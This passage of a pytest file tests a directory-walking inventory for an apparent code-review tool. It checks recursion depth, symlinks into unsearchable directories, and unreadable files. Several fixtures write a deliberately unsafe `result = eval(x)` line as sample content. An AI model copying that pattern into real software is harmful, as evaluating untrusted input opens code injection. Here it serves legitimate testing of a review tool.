    The first `_scandir_walk` recursed per directory level, one generator frame
    each. A chain of one-letter directories costs two bytes of path per level, so
    a tree well inside Linux's 4096-byte limit exhausts CPython's recursion limit
    — and `RecursionError` is neither `OSError` nor `ValueError`, so it leaves
    `walk`, reaches `cli.py` and becomes `internal error`, exit 3. One directory's
    depth would have ended the review of every other file. `os.walk` has been
    iterative since 3.12, so this was also a regression against what it replaced.

    The depth is read from the interpreter rather than written down: a fixed
    number passes by luck on a build with a higher limit, which is the assertion
    going quiet rather than the bug going away.
    """
    deep = tmp_path / "root"
    deep.mkdir()
    # One level at a time, and never `mkdir(parents=True)`: pathlib's own parent
    # walk recurses, so the fixture hit the limit before the code under test
    # could. A fixture that cannot be built says nothing about the traversal
    # either way. A single `/` and a parentless `mkdir` are each one call.
    here = deep
    try:
        for _ in range(sys.getrecursionlimit() + 100):
            here = here / "d"
            here.mkdir()
    except OSError:  # pragma: no cover - filesystem-dependent (PATH_MAX)
        pytest.skip("filesystem cannot hold a path that deep")
    (deep / "top.txt").write_text("x\n", encoding="utf-8")

    try:
        assert [entry.path for entry in inventory.walk(deep)] == ["top.txt"]
    finally:
        # Removed here, not left to pytest: see `_remove_deep`.
        _remove_deep(deep, here)
    _assert_removed(deep, here)


def test_a_link_into_an_unsearchable_directory_does_not_end_the_walk(tmp_path: Path) -> None:
    """M3.5 C2's class, reopened by a first version of this fix and caught in
    review before it shipped.

    `Path.is_symlink()` re-raises `EACCES` — it suppresses only not-found,
    not-a-directory, bad-descriptor and loop — and that version called it from
    outside `_escapes`'s `try`. Confirmed on CPython 3.12 as a non-root user:
    `walk()` died with `PermissionError: [Errno 13] Permission denied:
    '/root/x'`, so one symlink ended the review of the whole tree.

    **The *older* legs are what catch this one**, which is the opposite of the
    usual direction here and the opposite of what this docstring said for two
    rounds. Measured as uid 1000 on both interpreters, with the defect put back:
    3.12 raises `PermissionError` and 3.14 returns `False` and passes. The
    fixture `chmod`s a directory it owns to `0o000`, which its non-root owner
    cannot search either — so "CI runs as a user who can read everything" was
    false of this fixture, and the reason below it was the real one in neither
    version. Nothing about the matrix hides this; what hides it is a run as root,
    which the guard below skips on.

    Recorded rather than skipped, which is the C2 rule: the destination is
    unknown, so the link is a question (P9).
    """
    root = build_tree(tmp_path / "tree")
    # **Inside the root**, which a review corrected: with the closed directory a
    # sibling of the tree, `escapes_root` came back `True` from the path
    # comparison alone, so the assertion below held with the whole unresolvable
    # mechanism removed and proved only that the walk survived. Two reasons for
    # one answer cannot tell them apart — the class the reviewer's own §5 asks
    # about, found here rather than reasoned about.
    unreadable = root / "closed"
    unreadable.mkdir()
    (unreadable / "secret").write_text("x\n", encoding="utf-8")
    try:
        unreadable.chmod(0o000)
        (root / "into-the-dark").symlink_to(unreadable / "secret")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")
    try:
        # Asked with `read_bytes`, not `exists`. `Path.exists()` re-raises
        # `EACCES` on 3.11 and 3.12 — the very suppression gap this docstring is
        # about — so the first version of this guard raised `PermissionError`
        # before `walk()` was ever called, on the four jobs CI ran at the time
        # (it runs eight since 2026-12-28), while passing here because 3.14
        # returns `False`. Measured both ways.
        # A root check written in the idiom of the bug it checks for.
        try:
            (unreadable / "secret").read_bytes()
        except PermissionError:
            pass
        else:  # pragma: no cover - running as root
            pytest.skip("running as root: nothing is unsearchable")

        by_path = {entry.path: entry for entry in inventory.walk(root)}

        assert by_path["into-the-dark"].escapes_root
        # The half that matters: the rest of the tree was still reviewed.
        assert by_path["pkg/app.py"].sha256 is not None
    finally:
        unreadable.chmod(0o700)


def test_an_unreadable_file_does_not_end_the_walk(tmp_path: Path) -> None:
    """C2's other half. `_file_entry` calls `read_bytes()`, so one mode-000
    file raised `PermissionError` out of `walk()` and ended the review of every
    other file in the target — a target can therefore hide the whole tree
    behind one unreadable file.

    It is recorded rather than skipped. "I did not read this file" and "I read
    it and found nothing" are different states, and collapsing them is the H-1
    failure this project exists to notice, applied to the tool instead of to
    the harness.
    """
    root = build_tree(tmp_path / "tree")
    blocked = root / "pkg" / "locked.py"
    blocked.write_text("result = eval(x)\n", encoding="utf-8")
    blocked.chmod(0o000)

    try:
        blocked.read_bytes()
    except PermissionError:
        pass
    else:  # pragma: no cover - running as root ignores the mode
        blocked.chmod(0o644)
        pytest.skip("this user ignores file modes, so the file is not unreadable")

    try:
        by_path = {entry.path: entry for entry in inventory.walk(root)}
    finally:
        blocked.chmod(0o644)

    assert by_path["pkg/locked.py"].is_readable is False
    # No hash, because nothing was read. A hash here would be a claim about
    # bytes nobody saw.
    assert by_path["pkg/locked.py"].sha256 is None
    assert by_path["pkg/app.py"].is_readable is True
    assert by_path["pkg/app.py"].sha256 is not None


def test_an_unreadable_file_is_not_silently_absent(tmp_path: Path) -> None:
    """The test of the test. Skipping the file entirely would also stop the
    walk from raising, and every assertion above except the `is_readable` one
    would still pass — so this pins that the entry is present at all."""
    root = build_tree(tmp_path / "tree")
    before = {entry.path for entry in inventory.walk(root)}

    blocked = root / "pkg" / "locked.py"
    blocked.write_text("result = eval(x)\n", encoding="utf-8")
    blocked.chmod(0o000)
    try:
        blocked.read_bytes()
    except PermissionError:
        pass
    else:  # pragma: no cover - running as root ignores the mode
        blocked.chmod(0o644)
        pytest.skip("this user ignores file modes, so the file is not unreadable")

    try:
        after = {entry.path for entry in inventory.walk(root)}
    finally:
        blocked.chmod(0o644)

    assert after - before == {"pkg/locked.py"}
